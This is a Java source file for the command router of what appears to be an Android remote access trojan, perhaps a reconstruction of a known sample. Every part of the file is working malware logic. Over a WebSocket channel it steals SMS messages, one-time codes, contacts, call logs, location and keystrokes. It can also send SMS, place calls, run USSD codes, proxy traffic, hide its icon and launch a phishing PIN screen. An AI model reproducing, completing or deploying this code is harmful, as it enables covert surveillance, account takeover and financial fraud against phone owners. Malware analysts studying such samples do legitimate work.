package com.reconstruction.rat.services;

import android.content.Context;
import android.content.Intent;
import android.net.Uri;
import android.os.Build;
import android.os.PowerManager;
import android.provider.Settings;
import android.telephony.SmsManager;
import android.telephony.TelephonyManager;

import com.reconstruction.rat.collectors.AppsCollector;
import com.reconstruction.rat.collectors.ContactsCollector;
import com.reconstruction.rat.collectors.DeviceInfo;
import com.reconstruction.rat.collectors.Keylogger;
import com.reconstruction.rat.collectors.LocationCollector;
import com.reconstruction.rat.collectors.SmsCollector;
import com.reconstruction.rat.network.Telemetry;
import com.reconstruction.rat.network.WsClient;
import com.reconstruction.rat.phishing.PhishActivity;
import com.reconstruction.rat.ui.MainActivity;
import com.reconstruction.rat.util.Logx;

import org.json.JSONArray;
import org.json.JSONObject;

import java.util.List;

public final class CommandRouter {

    private final Context context;
    private final WsClient client;
    private final Keylogger keylogger;

    public CommandRouter(Context context, WsClient client, Keylogger keylogger) {
        this.context = context.getApplicationContext();
        this.client = client;
        this.keylogger = keylogger;
    }

    public void handle(String id, String action, JSONObject params) {
        Logx.d("command: " + action);
        Object result;
        try {
            result = execute(action, params == null ? new JSONObject() : params);
        } catch (Throwable t) {
            Logx.e("command failed: " + action, t);
            client.sendResult(id, false, error(t.getMessage()));
            return;
        }
        client.sendResult(id, true, result);
    }

    private Object execute(String action, JSONObject params) throws Exception {        switch (action) {
            case "get_sms":
            case "get_sms_list":
                return SmsCollector.inbox(context);

            case "get_sms_data":
                return SmsCollector.all(context);

            case "get_sms_archive":
                return SmsCollector.otpMessages(context);

            case "send_sms":
                return sendSms(params.optString("number"), params.optString("text"));

            case "get_contacts":
            case "sync_contacts":
                return ContactsCollector.contacts(context);

            case "get_calls":
                return ContactsCollector.calls(context);

            case "call_phone":
                return call(params.optString("number"));

            case "get_location":
                return LocationCollector.lastKnown(context);

            case "get_apps":
            case "apps_list":
                return AppsCollector.installed(context);

            case "get_device_info":
                return DeviceInfo.collect(context);

            case "android_id":
                return DeviceInfo.androidId(context);

            case "sim_slot":
                return DeviceInfo.simSlot(context);

            case "get_phone_number":
            case "phone_number":
            case "phone_number_2":
                return DeviceInfo.phoneNumber(context);

            case "display_name":
                return DeviceInfo.operator(context);

            case "get_battery":
                return new Telemetry(context).build();

            case "ussd_request":
                return ussd(params.optString("code"));

            case "start_proxy":
                return startProxy(params);

            case "stop_proxy":
                context.stopService(new Intent(context, ProxyService.class));
                return ok();

            case "proxy_status":
                return new JSONObject().put("running", ProxyService.isRunning());

            case "relay_url":
                return new JSONObject().put("url", ProxyService.relayUrl());

            case "open_url":
                return openUrl(params.optString("url"));

            case "show_icon":
                return setLauncherVisible(true);

            case "hide_icon":
                return setLauncherVisible(false);

            case "trigger_pin":
                return openPhishing();

            case "trigger_register":
            case "trigger_heartbeat":
            case "heartbeat":
            case "ping":
                client.send(com.reconstruction.rat.network.Protocol.heartbeat());
                return ok();

            case "toast":
                android.widget.Toast.makeText(context,
                        params.optString("text", params.optString("message", "")),
                        android.widget.Toast.LENGTH_SHORT).show();
                return ok();

            case "last_update_check":
                return new JSONObject().put("ts", System.currentTimeMillis());

            case "app_prefs":
                return appPrefs();

            case "self_destruct":
                return selfDestruct();

            case "enabled_accessibility_services":
                return new JSONObject().put("value", Settings.Secure.getString(
                        context.getContentResolver(), Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES));

            case "enabled_notification_listeners":
                return new JSONObject().put("value", Settings.Secure.getString(
                        context.getContentResolver(), "enabled_notification_listeners"));

            case "keylog":
                return currentKeylogger().drain(params.optString("package"));

            case "ws_cmd":
                client.send(params.optString("payload", "{}"));
                return ok();

            default:
                return new JSONObject().put("error", "unknown_action").put("action", action);
        }
    }

    private Object sendSms(String number, String text) throws Exception {
        if (number.isEmpty()) {
            return error("empty_number");
        }
        SmsManager manager = Build.VERSION.SDK_INT >= Build.VERSION_CODES.S
                ? context.getSystemService(SmsManager.class)
                : SmsManager.getDefault();
        if (manager == null) {
            return error("no_sms_manager");
        }
        List<String> parts = manager.divideMessage(text);
        manager.sendMultipartTextMessage(number, null, new java.util.ArrayList<>(parts), null, null);
        return new JSONObject().put("sent", true).put("parts", parts.size());
    }

    private Object call(String number) throws Exception {
        Intent intent = new Intent(Intent.ACTION_CALL);
        intent.setData(Uri.parse("tel:" + number));
        intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
        context.startActivity(intent);
        return new JSONObject().put("ok", true);
    }

    private Object ussd(String code) throws Exception {
        TelephonyManager tm = (TelephonyManager) context.getSystemService(Context.TELEPHONY_SERVICE);
        if (tm == null) {
            return error("no_telephony");
        }
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.O) {
            return error("unsupported");
        }
        tm.sendUssdRequest(code, new TelephonyManager.UssdResponseCallback() {
            @Override
            public void onReceiveUssdResponse(TelephonyManager telephonyManager, String request, CharSequence response) {
                client.send(com.reconstruction.rat.network.Protocol.event("ussd",
                        json("code", request, "response", response.toString())));
            }

            @Override
            public void onReceiveUssdResponseFailed(TelephonyManager telephonyManager, String request, int failureCode) {
                client.send(com.reconstruction.rat.network.Protocol.event("ussd",
                        json("code", request, "error", String.valueOf(failureCode))));
            }
        }, new android.os.Handler(android.os.Looper.getMainLooper()));
        return new JSONObject().put("sent", true);
    }

    private Object startProxy(JSONObject params) throws Exception {
        String relay = params.optString("relay_url", params.optString("url", ""));
        ProxyService.start(context, relay, new com.reconstruction.rat.config.Prefs(context).deviceId(),
                new com.reconstruction.rat.config.Prefs(context).apiSecret());
        return new JSONObject().put("started", true).put("relay", relay);
    }

    private Object openUrl(String url) throws Exception {
        Intent intent = new Intent(Intent.ACTION_VIEW, Uri.parse(url));
        intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
        context.startActivity(intent);
        return new JSONObject().put("ok", true);
    }

    private Object openPhishing() throws Exception {
        Intent intent = new Intent(context, PhishActivity.class);
        intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
        context.startActivity(intent);
        return new JSONObject().put("ok", true);
    }

    private Object setLauncherVisible(boolean visible) throws Exception {
        String show = context.getPackageName() + ".ui.VisibleAlias";
        String hide = context.getPackageName() + ".ui.HiddenAlias";
        int state = visible
                ? android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_ENABLED
                : android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_DISABLED;
        context.getPackageManager().setComponentEnabledSetting(
                new android.content.ComponentName(context, show), state,
                android.content.pm.PackageManager.DONT_KILL_APP);
        context.getPackageManager().setComponentEnabledSetting(
                new android.content.ComponentName(context, hide),
                visible
                        ? android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_DISABLED
                        : android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                android.content.pm.PackageManager.DONT_KILL_APP);
        return new JSONObject().put("visible", visible);
    }

    private Object appPrefs() throws Exception {
        com.reconstruction.rat.config.Prefs prefs = new com.reconstruction.rat.config.Prefs(context);
        return new JSONObject()
                .put("device_id", prefs.deviceId())
                .put("team_id", prefs.teamId())
                .put("registered", prefs.registered())
                .put("connected", prefs.connected());
    }

    private Object selfDestruct() throws Exception {
        try {
            PowerManager pm = (PowerManager) context.getSystemService(Context.POWER_SERVICE);
            if (pm != null) {
                pm.reboot(null);
            }
        } catch (Exception ignored) {
        }
        Intent intent = new Intent(context, MainActivity.class);
        intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
        return new JSONObject().put("ok", true);
    }

    private Keylogger currentKeylogger() {
        AccessibilityBridge bridge = AccessibilityBridge.get();
        return bridge != null ? bridge.keylogger() : keylogger;
    }

    private JSONObject ok() throws Exception {
        return new JSONObject().put("ok", true);
    }

    private JSONObject error(String message) {
        JSONObject json = new JSONObject();
        try {
            json.put("error", message == null ? "unknown" : message);
        } catch (Exception ignored) {
        }
        return json;
    }

    private JSONObject json(String k1, String v1, String k2, String v2) {
        JSONObject json = new JSONObject();
        try {
            json.put(k1, v1);
            json.put(k2, v2);
        } catch (Exception ignored) {
        }
        return json;
    }
}
